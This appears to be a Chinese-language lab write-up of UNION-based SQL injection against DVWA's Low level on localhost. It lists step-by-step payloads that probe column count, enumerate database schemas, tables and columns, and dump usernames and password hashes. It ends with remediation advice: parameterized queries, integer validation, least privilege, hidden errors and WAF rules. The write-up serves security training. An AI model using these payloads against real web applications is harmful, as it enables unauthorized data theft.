# DVWA SQL 注入 Low
## 环境
http://127.0.0.1/dvwa/vulnerabilities/sqli/

## 请求
GET /dvwa/vulnerabilities/sqli/?id=1&Submit=Submit

## Payload
```
1'                #尝试闭合/查看报错信息
1' order by 1#     #正常
1' order by 2#     #正常
1' order by 3#     #报错/可查询的只有两列
1' union select 1,2#    #两列都正常回显
1' union select 1,schema_name from information_schema.schemata#
1' union select 1,table_name from information_schema.tables where table_schema="dvwa"#
1' union select 1,column_name from information_schema.columns where table_schema="dvwa" and table_name="users"#
1' union select user,password from users#
```

## 关键响应
```
column_name
user_id
first_name
last_name
user
password
avatar
```

## 结论
id 参数被直接拼接进 SQL 语句，未做参数化/类型校验，导致 UNION 注入可读取 users 表的账号和密码哈希。
影响：数据泄露；结合其他表还可能读取更多业务数据。

## 修复建议
1. **参数化查询**：SQL 里用 `?` 占位，id 作为单独的值传入，数据库不会把输入当 SQL 执行。
2. **输入校验**：id 只允许整数，其他输入直接拒绝。
3. **最小权限**：网站连数据库的账号只给需要的权限，不用 root，不给 DROP/FILE。
4. **错误处理**：不把 SQL 报错显示给用户，详细错误只写服务器日志。
5. **WAF**：拦截 `union select` 等特征，作为额外一层防护。

**验证**：修复后 `id=1` 正常返回；原 payload 只被当作普通字符串，不再返回 users 数据。